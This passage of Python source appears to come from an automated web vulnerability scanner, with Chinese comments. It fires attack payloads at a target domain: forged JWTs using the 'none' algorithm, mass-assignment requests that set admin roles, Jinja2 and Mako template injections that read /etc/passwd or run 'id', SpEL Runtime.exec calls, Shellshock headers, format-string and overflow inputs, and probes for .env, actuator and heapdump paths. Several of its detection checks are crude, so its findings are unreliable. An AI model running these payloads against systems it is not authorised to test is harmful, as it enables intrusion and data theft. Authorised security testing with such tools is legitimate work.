                                    })
                                    break
                            except:
                                pass

                        # 尝试None算法绕过
                        none_header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
                        forged_token = f"{none_header}.{parts[1]}."
                        jwt_issues.append({
                            "type": "JWT Algorithm Confusion",
                            "desc": "可能存在None算法绕过（需验证）",
                            "severity": "高危",
                            "cvss": 8.0,
                            "forged_token": forged_token[:80]
                        })

                    # RS256到HS256算法混淆
                    if alg == 'RS256':
                        jwt_issues.append({
                            "type": "JWT RS256 to HS256 Confusion",
                            "desc": "可能存在RS256转HS256算法混淆攻击",
                            "severity": "高危",
                            "cvss": 8.5
                        })

                    # 检查敏感信息泄露
                    sensitive_keys = ['password', 'secret', 'key', 'credit', 'ssn', 'card']
                    for key in payload_data:
                        if any(s in key.lower() for s in sensitive_keys):
                            jwt_issues.append({
                                "type": "JWT Sensitive Data Exposure",
                                "desc": f"JWT Payload包含敏感字段: {key}",
                                "severity": "中危",
                                "cvss": 5.5
                            })

                    # 检查过期时间
                    if 'exp' not in payload_data:
                        jwt_issues.append({
                            "type": "JWT No Expiration",
                            "desc": "JWT没有设置过期时间(exp)，token永久有效",
                            "severity": "中危",
                            "cvss": 5.0
                        })

            except Exception as e:
                self._log(f"JWT解析失败: {e}", "WARN")

        # 4. 检查未授权API访问（不需要JWT即可访问的敏感接口）
        protected_endpoints = ["/api/user/profile", "/api/user/info", "/api/account",
                              "/api/admin", "/api/v1/user", "/api/v1/admin",
                              "/api/me", "/api/whoami", "/api/verify"]

        def check_no_auth(endpoint):
            if self.is_stopped():
                return None
            try:
                # 不带任何认证信息访问
                resp = self.session.get(f"{base_url}{endpoint}", timeout=6, allow_redirects=False,
                    headers={"Authorization": ""})
                if resp.status_code == 200 and len(resp.text) > 20:
                    return {
                        "endpoint": endpoint,
                        "status": resp.status_code,
                        "evidence": f"无需JWT认证即可访问 {endpoint}"
                    }
            except:
                pass
            return None

        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {executor.submit(check_no_auth, ep): ep for ep in protected_endpoints}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    jwt_issues.append({
                        "type": "JWT Missing Validation",
                        "desc": result["evidence"],
                        "severity": "高危",
                        "cvss": 8.0
                    })
                    self._log(f"[!] JWT认证缺失: {result['endpoint']}", "WARN")

        # 添加漏洞
        for issue in jwt_issues:
            vuln = {
                "type": f"JWT Vulnerability - {issue['type']}",
                "severity": issue.get("severity", "中危"),
                "cvss": issue.get("cvss", 5.0),
                "detail": issue["desc"],
                "url": base_url,
                "proof": issue.get("forged_token", issue["desc"])[:120]
            }
            if not any(v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["jwt_scan"] = {"found": len(jwt_issues), "token_found": jwt_token is not None}
        self._log(f"JWT探测完成，发现 {len(jwt_issues)} 个JWT弱点")

    def api_security_scan(self):
        """API安全测试 - 批量赋值、速率限制、信息泄露、GraphQL"""
        self._log("开始API安全测试...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        api_issues = []

        # 1. 批量赋值(Mass Assignment)测试
        mass_assign_endpoints = ["/api/user", "/api/profile", "/api/account",
                                "/api/settings", "/api/v1/user", "/api/v1/account"]
        mass_assign_payloads = [
            '{"role":"admin","is_admin":true}',
            '{"admin":true,"role":"administrator"}',
            '{"is_admin":1,"role":"admin"}',
            '{"permissions":["*"],"role":"superuser"}',
            '{"verified":true,"email_verified":true}',
            '{"balance":999999,"credit":999999}',
        ]

        def check_mass_assign(endpoint, payload):
            if self.is_stopped():
                return None
            try:
                resp = self.session.put(f"{base_url}{endpoint}",
                    data=payload,
                    headers={"Content-Type": "application/json"},
                    timeout=6, allow_redirects=False)
                if resp.status_code in [200, 201, 204]:
                    success_indicators = ['success', 'updated', 'saved', 'admin', 'role']
                    if any(ind in resp.text.lower() for ind in success_indicators):
                        return {
                            "type": "Mass Assignment",
                            "endpoint": endpoint,
                            "payload": payload[:50],
                            "status": resp.status_code,
                            "evidence": f"批量赋值漏洞: {endpoint} 接受了 {payload[:30]}"
                        }
            except:
                pass
            return None

        # 2. 速率限制测试
        rate_limit_endpoints = ["/api/login", "/api/auth/login", "/login",
                               "/api/v1/login", "/api/password/reset"]

        def check_rate_limit(endpoint):
            if self.is_stopped():
                return None
            try:
                # 快速发送20个请求
                success_count = 0
                for i in range(20):
                    if self.is_stopped():
                        break
                    try:
                        resp = self.session.post(f"{base_url}{endpoint}",
                            data='{"username":"test","password":"wrong_pass"}',
                            headers={"Content-Type": "application/json"},
                            timeout=3, allow_redirects=False)
                        if resp.status_code not in [429, 503]:
                            success_count += 1
                    except:
                        pass

                if success_count >= 15:  # 20个请求中15个以上没有被限制
                    return {
                        "type": "Missing Rate Limit",
                        "endpoint": endpoint,
                        "requests_sent": 20,
                        "blocked": 20 - success_count,
                        "evidence": f"无速率限制: {endpoint} 发送{success_count}/20个请求未被阻止"
                    }
            except:
                pass
            return None

        # 3. API信息泄露测试
        info_leak_paths = [
            "/api", "/api/", "/api/v1", "/api/v2", "/api/version",
            "/api/swagger", "/api-docs", "/api/openapi", "/api/spec",
            "/api/health", "/api/status", "/api/info", "/api/config",
            "/api/debug", "/api/test", "/api/__list__",
            "/swagger-ui.html", "/swagger.json", "/openapi.json",
            "/api/swagger-ui.html", "/api/swagger.json",
            "/.well-known/openapi", "/redoc", "/api/redoc",
        ]

        def check_info_leak(path):
            if self.is_stopped():
                return None
            try:
                resp = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)
                if resp.status_code == 200 and len(resp.text) > 50:
                    api_indicators = ['swagger', 'openapi', 'paths', 'endpoints',
                                     'api_key', 'token', 'version', 'documentation',
                                     'host', 'basePath', 'schemes']
                    matched = [ind for ind in api_indicators if ind.lower() in resp.text.lower()]
                    if matched:
                        return {
                            "type": "API Info Leak",
                            "path": path,
                            "status": resp.status_code,
                            "indicators": matched,
                            "evidence": f"API文档泄露: {path} 暴露了 {matched}",
                            "body_snippet": resp.text[:200]
                        }
            except:
                pass
            return None

        # 4. GraphQL测试
        graphql_paths = ["/graphql", "/api/graphql", "/graphiql", "/api/graphiql",
                        "/playground", "/api/playground", "/v1/graphql", "/query"]
        graphql_payloads = [
            '{"query":"{__schema{types{name}}}"}',
            '{"query":"{__type(name:\\"User\\"){fields{name}}}"}',
            '{"query":"{user{id,email,password}}"}',
        ]

        def check_graphql(path, payload):
            if self.is_stopped():
                return None
            try:
                resp = self.session.post(f"{base_url}{path}",
                    data=payload,
                    headers={"Content-Type": "application/json"},
                    timeout=6, allow_redirects=False)
                if resp.status_code == 200:
                    if '__schema' in resp.text or '__type' in resp.text:
                        return {
                            "type": "GraphQL Introspection",
                            "path": path,
                            "status": resp.status_code,
                            "evidence": f"GraphQL内省开启: {path} 泄露了Schema信息",
                            "body_snippet": resp.text[:200]
                        }
                    if 'errors' not in resp.text.lower() and len(resp.text) > 10:
                        return {
                            "type": "GraphQL Query Injection",
                            "path": path,
                            "payload": payload[:50],
                            "status": resp.status_code,
                            "evidence": f"GraphQL查询执行: {path}",
                            "body_snippet": resp.text[:200]
                        }
            except:
                pass
            return None

        # 多线程执行
        with ThreadPoolExecutor(max_workers=15) as executor:
            # 批量赋值
            futures = {}
            for ep in mass_assign_endpoints:
                for payload in mass_assign_payloads:
                    futures[executor.submit(check_mass_assign, ep, payload)] = (ep, payload)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    api_issues.append(result)
                    self._log(f"[!] API漏洞(批量赋值): {result['endpoint']}", "WARN")

        # 速率限制测试
        for ep in rate_limit_endpoints:
            if self.is_stopped():
                break
            result = check_rate_limit(ep)
            if result:
                api_issues.append(result)
                self._log(f"[!] API漏洞(无速率限制): {ep}", "WARN")

        # 信息泄露和GraphQL
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {}
            for path in info_leak_paths:
                futures[executor.submit(check_info_leak, path)] = path
            for path in graphql_paths:
                for payload in graphql_payloads:
                    futures[executor.submit(check_graphql, path, payload)] = (path, payload)

            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    api_issues.append(result)
                    self._log(f"[!] API漏洞({result['type']}): {result.get('path', '')}", "WARN")

        # 添加漏洞
        for a in api_issues:
            if a["type"] == "Mass Assignment":
                severity, cvss = "高危", 8.0
            elif a["type"] == "GraphQL Introspection":
                severity, cvss = "中危", 5.5
            elif a["type"] == "Missing Rate Limit":
                severity, cvss = "中危", 5.0
            elif a["type"] == "API Info Leak":
                severity, cvss = "中危", 5.5
            else:
                severity, cvss = "中危", 5.0

            vuln = {
                "type": f"API Security - {a['type']}",
                "severity": severity,
                "cvss": cvss,
                "detail": a["evidence"],
                "url": f"{base_url}{a.get('endpoint', a.get('path', ''))}",
                "proof": f"HTTP {a.get('status', 'N/A')} | {a.get('body_snippet', a.get('evidence', ''))[:80]}"
            }
            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)

        self.results["api_security_scan"] = {"found": len(api_issues)}
        self._log(f"API安全测试完成，发现 {len(api_issues)} 个API安全问题")

    def python_vuln_scan(self):
        """Python漏洞探测 - 检测Python应用特有漏洞"""
        self._log("开始Python漏洞探测...")
        if self.is_stopped():
            return
        
        http_info = self.results.get("http_info", {})
        if not http_info:
            return
        
        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"
        
        python_issues = []
        
        # 1. Python调试接口探测
        debug_paths = [
            ("/console", "Python Flask调试控制台"),
            ("/__debug__", "Django调试接口"),
            ("/_debug/", "Debug工具栏"),
            ("/debug/", "调试接口"),
            ("/ Werkzeug/", "Werkzeug调试器"),
            ("/api/debug", "API调试接口"),
        ]
        
        # 2. Python特有路径探测
        python_paths = [
            ("/requirements.txt", "Python依赖文件"),
            ("/Pipfile", "Pipfile依赖文件"),
            ("/Pipfile.lock", "Pipfile锁文件"),
            ("/setup.py", "Python安装脚本"),
            ("/setup.cfg", "Python配置文件"),
            ("/pyproject.toml", "Python项目配置"),
            ("/poetry.lock", "Poetry锁文件"),
            ("/.python-version", "Python版本文件"),
            ("/manage.py", "Django管理脚本"),
            ("/wsgi.py", "WSGI入口文件"),
            ("/asgi.py", "ASGI入口文件"),
            ("/celerybeat-schedule", "Celery调度文件"),
            ("/celerybeat.pid", "Celery PID文件"),
            ("/.env", "环境变量文件"),
            ("/.flaskenv", "Flask环境文件"),
            ("/config.py", "Python配置文件"),
            ("/settings.py", "Django设置文件"),
            ("/local_settings.py", "本地设置文件"),
            ("/__pycache__/", "Python缓存目录"),
            ("/.pytest_cache/", "Pytest缓存"),
            ("/.mypy_cache/", "MyPy缓存"),
            ("/.tox/", "Tox测试目录"),
            ("/.coverage", "覆盖率文件"),
            ("/htmlcov/", "HTML覆盖率报告"),
            ("/.git/config", "Git配置"),
        ]
        
        # 3. Python模板注入探测 (Jinja2/Mako/Django)
        ssti_payloads = [
            ("{{7*7}}", "Jinja2基本注入"),
            ("{{7*'7'}}", "Jinja2字符串乘法"),
            ("{{config}}", "Jinja2配置泄露"),
            ("{{config.items()}}", "Jinja2配置项泄露"),
            ("{{''.__class__.__mro__[1].__subclasses__()}}", "Jinja2类链注入"),
            ("{{request.application.__self__._get_data_for_json}}", "Flask请求对象泄露"),
            ("{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}", "Jinja2文件读取"),
            ("{%import os%}{{os.popen('id').read()}}", "Mako模板注入"),
            ("${7*7}", "Mako/FreeMarker注入"),
            ("#{7*7}", "Ruby ERB注入"),
            ("*{7*7}", "Thymeleaf注入"),
        ]
        
        def check_python_path(path, desc):
            if self.is_stopped():
                return None
            try:
                resp = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)
                if resp.status_code == 200 and len(resp.text) > 0:
                    # 验证内容真实性
                    if path == "/requirements.txt" and ("=" in resp.text or ">" in resp.text or "#" in resp.text):
                        return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text)}
                    elif path == "/console" and ("Werkzeug" in resp.text or "console" in resp.text.lower()):
                        return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text)}
                    elif path == "/.env" and ("=" in resp.text and len(resp.text) > 5):
                        return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text)}
                    elif resp.status_code == 200 and len(resp.text) > 10 and not resp.text.startswith("<!DOCTYPE"):
                        return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text)}
            except:
                pass
            return None
        
        def check_ssti(endpoint, payload, desc):
            if self.is_stopped():
                return None
            try:
                test_url = f"{base_url}{endpoint}?name={requests.utils.quote(payload)}&q={requests.utils.quote(payload)}&input={requests.utils.quote(payload)}"
                resp = self.session.get(test_url, timeout=6, allow_redirects=False)
                # 检查是否执行了模板
                if "49" in resp.text and "7*7" in payload:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "模板执行: 7*7=49"}
                if "config" in resp.text.lower() and "config" in payload.lower():
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "配置信息泄露"}
                if "root:" in resp.text or "daemon:" in resp.text:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "文件读取成功"}
                if "uid=" in resp.text and "gid=" in resp.text:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "命令执行成功"}
            except:
                pass
            return None
        
        # 多线程探测
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {executor.submit(check_python_path, p, d): (p, d) for p, d in python_paths}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    python_issues.append(result)
                    self._log(f"[!] Python文件泄露: {result['path']} ({result['desc']})", "WARN")
        
        # SSTI探测
        test_endpoints = ["/", "/search", "/render", "/template", "/preview", "/api/render"]
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {}
            for ep in test_endpoints:
                for payload, desc in ssti_payloads:
                    futures[executor.submit(check_ssti, ep, payload, desc)] = (ep, payload)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    python_issues.append(result)
                    self._log(f"[!] Python SSTI: {result['endpoint']} - {result['evidence']}", "WARN")
        
        # 添加漏洞
        for p in python_issues:
            if "console" in p.get("path", "").lower() or "Werkzeug" in p.get("desc", ""):
                severity, cvss = "超高危", 9.5
            elif ".env" in p.get("path", "") or "config" in p.get("path", "").lower() or "settings" in p.get("path", "").lower():
                severity, cvss = "高危", 8.0
            elif "SSTI" in p.get("desc", "") or "模板注入" in p.get("desc", ""):
                severity, cvss = "超高危", 9.5
            elif "requirements" in p.get("path", "") or "Pipfile" in p.get("path", ""):
                severity, cvss = "低危", 3.5
            else:
                severity, cvss = "中危", 5.0
            
            vuln = {
                "type": "Python Application Vulnerability",
                "severity": severity,
                "cvss": cvss,
                "detail": f"Python应用漏洞: {p.get('desc', '未知')} - {p.get('path', p.get('endpoint', ''))}",
                "url": f"{base_url}{p.get('path', p.get('endpoint', ''))}",
                "proof": f"HTTP {p.get('status', 'N/A')} | {p.get('evidence', '大小: ' + str(p.get('size', 'N/A')) + ' bytes')}"
            }
            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)
        
        self.results["python_vuln_scan"] = {"found": len(python_issues)}
        self._log(f"Python漏洞探测完成，发现 {len(python_issues)} 个问题")

    def java_vuln_scan(self):
        """Java漏洞探测 - 检测Java应用特有漏洞"""
        self._log("开始Java漏洞探测...")
        if self.is_stopped():
            return
        
        http_info = self.results.get("http_info", {})
        if not http_info:
            return
        
        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"
        
        java_issues = []
        
        # 1. Java敏感文件探测
        java_paths = [
            ("/WEB-INF/web.xml", "Java Web配置文件"),
            ("/WEB-INF/classes/", "Java类文件目录"),
            ("/WEB-INF/lib/", "Java库文件目录"),
            ("/META-INF/MANIFEST.MF", "Java Manifest文件"),
            ("/META-INF/maven/", "Maven元数据"),
            ("/pom.xml", "Maven项目文件"),
            ("/build.gradle", "Gradle构建文件"),
            ("/build.xml", "Ant构建文件"),
            ("/application.properties", "Spring配置文件"),
            ("/application.yml", "Spring YAML配置"),
            ("/application-dev.properties", "开发环境配置"),
            ("/application-prod.properties", "生产环境配置"),
            ("/.classpath", "Eclipse类路径"),
            ("/.project", "Eclipse项目文件"),
            ("/.settings/", "Eclipse设置目录"),
            ("/gradle.properties", "Gradle属性文件"),
            ("/gradlew", "Gradle Wrapper脚本"),
            ("/mvnw", "Maven Wrapper脚本"),
            ("/.mvn/", "Maven Wrapper目录"),
            ("/logback.xml", "Logback日志配置"),
            ("/log4j.xml", "Log4j配置文件"),
            ("/log4j2.xml", "Log4j2配置文件"),
            ("/ibatis-config.xml", "iBatis配置"),
            ("/mybatis-config.xml", "MyBatis配置"),
            ("/struts.xml", "Struts配置文件"),
            ("/struts-default.xml", "Struts默认配置"),
            ("/spring-mvc.xml", "Spring MVC配置"),
            ("/applicationContext.xml", "Spring上下文配置"),
            ("/dispatcher-servlet.xml", "Dispatcher Servlet配置"),
            ("/hibernate.cfg.xml", "Hibernate配置"),
        ]
        
        # 2. Java反序列化探测
        deserialization_endpoints = [
            "/api/deserialize", "/api/object", "/api/read",
            "/invoker/read", "/jmx-console", "/webconsole",
            "/api/rpc", "/api/jsonrpc", "/api/xmlrpc",
        ]
        
        # 3. Java SpEL注入探测
        spel_payloads = [
            ("#{7*7}", "SpEL基本注入"),
            ("#{T(java.lang.Runtime).getRuntime().exec('id')}", "SpEL命令执行"),
            ("${7*7}", "Spring EL注入"),
            ("${T(java.lang.Runtime).getRuntime().exec('id')}", "Spring EL命令执行"),
            ("#{systemProperties}", "SpEL系统属性泄露"),
            ("#{environment}", "SpEL环境信息泄露"),
        ]
        
        # 4. Spring Boot Actuator探测
        actuator_paths = [
            ("/actuator", "Actuator根"),
            ("/actuator/env", "环境变量"),
            ("/actuator/configprops", "配置属性"),
            ("/actuator/beans", "Bean列表"),
            ("/actuator/mappings", "URL映射"),
            ("/actuator/heapdump", "堆转储"),
            ("/actuator/threaddump", "线程转储"),
            ("/actuator/metrics", "指标数据"),
            ("/actuator/health", "健康检查"),
            ("/actuator/info", "应用信息"),
            ("/actuator/loggers", "日志配置"),
            ("/actuator/auditevents", "审计事件"),
            ("/actuator/scheduledtasks", "定时任务"),
            ("/actuator/httptrace", "HTTP跟踪"),
        ]
        
        def check_java_path(path, desc):
            if self.is_stopped():
                return None
            try:
                resp = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)
                if resp.status_code == 200 and len(resp.text) > 0:
                    return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text), "snippet": resp.text[:100]}
                if resp.status_code in [401, 403]:
                    return {"path": path, "desc": desc + "(受限)", "status": resp.status_code, "size": 0, "snippet": ""}
            except:
                pass
            return None
        
        def check_spel(endpoint, payload, desc):
            if self.is_stopped():
                return None
            try:
                test_url = f"{base_url}{endpoint}?name={requests.utils.quote(payload)}&q={requests.utils.quote(payload)}"
                resp = self.session.get(test_url, timeout=6, allow_redirects=False)
                if "49" in resp.text and "7*7" in payload:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "SpEL执行: 7*7=49"}
                if "uid=" in resp.text and "gid=" in resp.text:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "命令执行成功"}
                if "systemProperties" in resp.text or "environment" in resp.text:
                    return {"endpoint": endpoint, "payload": payload, "desc": desc, "evidence": "信息泄露"}
            except:
                pass
            return None
        
        # 多线程探测
        all_paths = java_paths + actuator_paths
        with ThreadPoolExecutor(max_workers=20) as executor:
            futures = {executor.submit(check_java_path, p, d): (p, d) for p, d in all_paths}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    java_issues.append(result)
                    self._log(f"[!] Java文件泄露: {result['path']} ({result['desc']})", "WARN")
        
        # SpEL注入探测
        test_endpoints = ["/", "/search", "/api/eval", "/api/expression", "/api/spel"]
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {}
            for ep in test_endpoints:
                for payload, desc in spel_payloads:
                    futures[executor.submit(check_spel, ep, payload, desc)] = (ep, payload)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    java_issues.append(result)
                    self._log(f"[!] Java SpEL注入: {result['endpoint']} - {result['evidence']}", "WARN")
        
        # 添加漏洞
        for j in java_issues:
            if "actuator/env" in j.get("path", "") or "actuator/configprops" in j.get("path", "") or "heapdump" in j.get("path", ""):
                severity, cvss = "超高危", 9.5
            elif "SpEL" in j.get("desc", "") or "命令执行" in j.get("evidence", ""):
                severity, cvss = "超高危", 9.8
            elif "web.xml" in j.get("path", "") or "application.properties" in j.get("path", "") or "application.yml" in j.get("path", ""):
                severity, cvss = "高危", 7.5
            elif "actuator" in j.get("path", ""):
                severity, cvss = "高危", 7.0
            elif "pom.xml" in j.get("path", "") or "build.gradle" in j.get("path", ""):
                severity, cvss = "低危", 3.5
            else:
                severity, cvss = "中危", 5.0
            
            vuln = {
                "type": "Java Application Vulnerability",
                "severity": severity,
                "cvss": cvss,
                "detail": f"Java应用漏洞: {j.get('desc', '未知')} - {j.get('path', j.get('endpoint', ''))}",
                "url": f"{base_url}{j.get('path', j.get('endpoint', ''))}",
                "proof": f"HTTP {j.get('status', 'N/A')} | {j.get('evidence', j.get('snippet', '大小: ' + str(j.get('size', 'N/A')) + ' bytes')[:80])}"
            }
            if not any(v["url"] == vuln["url"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)
        
        self.results["java_vuln_scan"] = {"found": len(java_issues)}
        self._log(f"Java漏洞探测完成，发现 {len(java_issues)} 个问题")

    def c_vuln_scan(self):
        """C/C++漏洞探测 - 检测C/C++应用和CGI漏洞"""
        self._log("开始C/C++漏洞探测...")
        if self.is_stopped():
            return
        
        http_info = self.results.get("http_info", {})
        if not http_info:
            return
        
        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"
        
        c_issues = []
        
        # 1. CGI脚本探测
        cgi_paths = [
            ("/cgi-bin/", "CGI目录"),
            ("/cgi-bin/printenv", "CGI printenv"),
            ("/cgi-bin/test-cgi", "CGI测试脚本"),
            ("/cgi-bin/echo", "CGI echo"),
            ("/cgi-bin/hello", "CGI hello"),
            ("/cgi-bin/count", "CGI计数器"),
            ("/cgi-bin/php", "CGI PHP"),
            ("/cgi-bin/php5", "CGI PHP5"),
            ("/cgi-sys/", "CGI系统目录"),
            ("/cgi-sys/defaultwebpage.cgi", "cPanel默认页面"),
            ("/cgi-sys/realsignup.cgi", "cPanel注册"),
            ("/cgi-sys/guestbook.cgi", "cPanel留言板"),
        ]
        
        # 2. C/C++编译文件探测
        binary_paths = [
            ("/a.out", "默认编译输出"),
            ("/app", "应用二进制"),
            ("/server", "服务器二进制"),
            ("/main", "主程序二进制"),
            ("/program", "程序二进制"),
            ("/bin/app", "bin目录应用"),
            ("/bin/server", "bin目录服务器"),
            ("/sbin/app", "sbin目录应用"),
            ("/usr/bin/app", "usr/bin应用"),
            ("/usr/local/bin/app", "local/bin应用"),
        ]
        
        # 3. Shellshock探测 (CVE-2014-6271)
        shellshock_payloads = [
            ('() { :;}; echo "shellshock_test";', "Shellshock基本检测"),
            ('() { :;}; /bin/id', "Shellshock命令执行"),
            ('() { :;}; /bin/cat /etc/passwd', "Shellshock文件读取"),
        ]
        
        # 4. 缓冲区溢出探测 (通过超长参数)
        overflow_payloads = [
            ("A" * 1000, "短缓冲区溢出"),
            ("A" * 5000, "中等缓冲区溢出"),
            ("A" * 10000, "长缓冲区溢出"),
            ("A" * 50000, "超长缓冲区溢出"),
        ]
        
        # 5. 格式化字符串漏洞探测
        format_string_payloads = [
            ("%x%x%x%x", "格式化字符串-十六进制"),
            ("%s%s%s%s", "格式化字符串-字符串"),
            ("%n%n%n%n", "格式化字符串-写入"),
            ("%p%p%p%p", "格式化字符串-指针"),
            ("AAAA%08x.%08x.%08x.%08x", "格式化字符串-精确"),
        ]
        
        # 6. C/C++源码文件探测
        source_paths = [
            ("/main.c", "C源码"),
            ("/main.cpp", "C++源码"),
            ("/server.c", "服务器源码"),
            ("/server.cpp", "服务器C++源码"),
            ("/Makefile", "Makefile"),
            ("/CMakeLists.txt", "CMake配置"),
            ("/config.h", "C头文件配置"),
            ("/config.hpp", "C++头文件配置"),
            ("/.gdbinit", "GDB初始化文件"),
            ("/core", "Core转储文件"),
            ("/core.dump", "Core转储文件"),
            ("/dump.core", "Core转储文件"),
        ]
        
        def check_c_path(path, desc):
            if self.is_stopped():
                return None
            try:
                resp = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)
                if resp.status_code == 200 and len(resp.text) > 0:
                    return {"path": path, "desc": desc, "status": resp.status_code, "size": len(resp.text), "snippet": resp.text[:100]}
            except:
                pass
            return None
        
        def check_shellshock(endpoint, payload, desc):
            if self.is_stopped():
                return None
            try:
                # 通过User-Agent发送Shellshock payload
                headers = {"User-Agent": payload, "Referer": payload, "Cookie": payload}
                resp = self.session.get(f"{base_url}{endpoint}", headers=headers, timeout=6, allow_redirects=False)
                if "shellshock_test" in resp.text:
                    return {"endpoint": endpoint, "payload": payload[:30], "desc": desc, "evidence": "Shellshock确认: 响应包含标记"}
                if "uid=" in resp.text and "gid=" in resp.text:
                    return {"endpoint": endpoint, "payload": payload[:30], "desc": desc, "evidence": "命令执行成功"}
                if "root:" in resp.text and "daemon:" in resp.text:
                    return {"endpoint": endpoint, "payload": payload[:30], "desc": desc, "evidence": "文件读取成功"}
            except:
                pass
            return None
        
        def check_overflow(endpoint, payload, desc):
            if self.is_stopped():
                return None
            try:
                test_url = f"{base_url}{endpoint}?id={requests.utils.quote(payload)}&buf={requests.utils.quote(payload)}"
                resp = self.session.get(test_url, timeout=8, allow_redirects=False)
                # 检测崩溃标志
                if resp.status_code == 500:
                    return {"endpoint": endpoint, "payload_len": len(payload), "desc": desc, "evidence": f"服务器500错误 - 可能缓冲区溢出崩溃"}
                if "Segmentation fault" in resp.text or "stack smashing" in resp.text:
                    return {"endpoint": endpoint, "payload_len": len(payload), "desc": desc, "evidence": "检测到段错误/栈溢出"}
            except:
                pass
            return None
        
        def check_format_string(endpoint, payload, desc):
            if self.is_stopped():
                return None
            try:
                test_url = f"{base_url}{endpoint}?fmt={requests.utils.quote(payload)}"
                resp = self.session.get(test_url, timeout=6, allow_redirects=False)
                # 检测格式化字符串执行
                if "41414141" in resp.text or "bffff" in resp.text or "0x" in resp.text:
                    return {"endpoint": endpoint, "payload": payload[:20], "desc": desc, "evidence": "格式化字符串执行成功"}
                if resp.status_code == 500 and "format" in resp.text.lower():
                    return {"endpoint": endpoint, "payload": payload[:20], "desc": desc, "evidence": "格式化字符串错误"}
            except:
                pass
            return None
        
        # 多线程探测
        all_paths = cgi_paths + binary_paths + source_paths
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {executor.submit(check_c_path, p, d): (p, d) for p, d in all_paths}
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    c_issues.append(result)
                    self._log(f"[!] C/C++文件发现: {result['path']} ({result['desc']})", "WARN")
        
        # Shellshock探测
        cgi_endpoints = ["/cgi-bin/test-cgi", "/cgi-bin/printenv", "/cgi-sys/defaultwebpage.cgi", "/"]
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = {}
            for ep in cgi_endpoints:
                for payload, desc in shellshock_payloads:
                    futures[executor.submit(check_shellshock, ep, payload, desc)] = (ep, payload)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    c_issues.append(result)
                    self._log(f"[!] Shellshock漏洞: {result['endpoint']} - {result['evidence']}", "WARN")
        
        # 缓冲区溢出和格式化字符串探测
        test_endpoints = ["/", "/api", "/search", "/login", "/input", "/data"]
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = {}
            for ep in test_endpoints:
                for payload, desc in overflow_payloads:
                    futures[executor.submit(check_overflow, ep, payload, desc)] = (ep, desc)
                for payload, desc in format_string_payloads:
                    futures[executor.submit(check_format_string, ep, payload, desc)] = (ep, desc)
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    c_issues.append(result)
                    self._log(f"[!] C/C++漏洞: {result.get('endpoint', '')} - {result['evidence']}", "WARN")
        
        # 添加漏洞
        for c in c_issues:
            if "Shellshock" in c.get("desc", ""):
                severity, cvss = "超高危", 10.0
            elif "缓冲区溢出" in c.get("desc", "") and "500" in c.get("evidence", ""):
                severity, cvss = "高危", 9.0
            elif "格式化字符串" in c.get("desc", ""):
                severity, cvss = "高危", 8.5
            elif "core" in c.get("path", "").lower() or ".gdbinit" in c.get("path", ""):
                severity, cvss = "高危", 7.5
            elif ".c" in c.get("path", "") or ".cpp" in c.get("path", "") or "Makefile" in c.get("path", ""):
                severity, cvss = "中危", 5.0
            else:
                severity, cvss = "中危", 5.0
            
            vuln = {
                "type": "C/C++ Application Vulnerability",
                "severity": severity,
                "cvss": cvss,
                "detail": f"C/C++应用漏洞: {c.get('desc', '未知')} - {c.get('path', c.get('endpoint', ''))}",
                "url": f"{base_url}{c.get('path', c.get('endpoint', ''))}",
                "proof": f"HTTP {c.get('status', 'N/A')} | {c.get('evidence', c.get('snippet', '大小: ' + str(c.get('size', 'N/A')) + ' bytes')[:80])}"
            }
            if not any(v["url"] == vuln["url"] and v["type"] == vuln["type"] for v in self.results["vulnerabilities"]):
                self._add_vulnerability(vuln)
        
